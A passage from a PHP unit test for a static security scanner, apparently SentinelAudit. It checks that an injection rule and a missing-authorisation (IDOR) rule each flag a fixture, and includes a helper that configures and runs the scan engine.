        $article->forceDelete();
    }
}
PHP
        );
        $this->assertCount(1, $this->scanTargets([$caseVuln], ['PHP_DANGEROUS_INJECTION']));
        $this->assertCount(1, $this->scanTargets([$caseVuln], ['PHP_IDOR_MISSING_AUTHZ']));
    }

    /**
     * @param list<ScanTarget> $targets
     * @param list<string> $onlyRules
     * @return list<\SentinelAudit\Core\Finding>
     */
    private function scanTargets(array $targets, array $onlyRules): array
    {
        $config = new Config(null, null, ['.'], true, 2097152, [], ['forms-db' => true, 'auth-access' => true, 'secrets-config' => true, 'php-laravel' => true, 'vue-frontend' => true, 'live-http' => true, 'custom' => true], [], [], [], null, true, [], [], [], [], [], $onlyRules);
        $registry = DefaultRuleSet::createRegistry($config);

        return (new ScannerEngine($registry))->scan($targets, $config)->findings;
    }
}
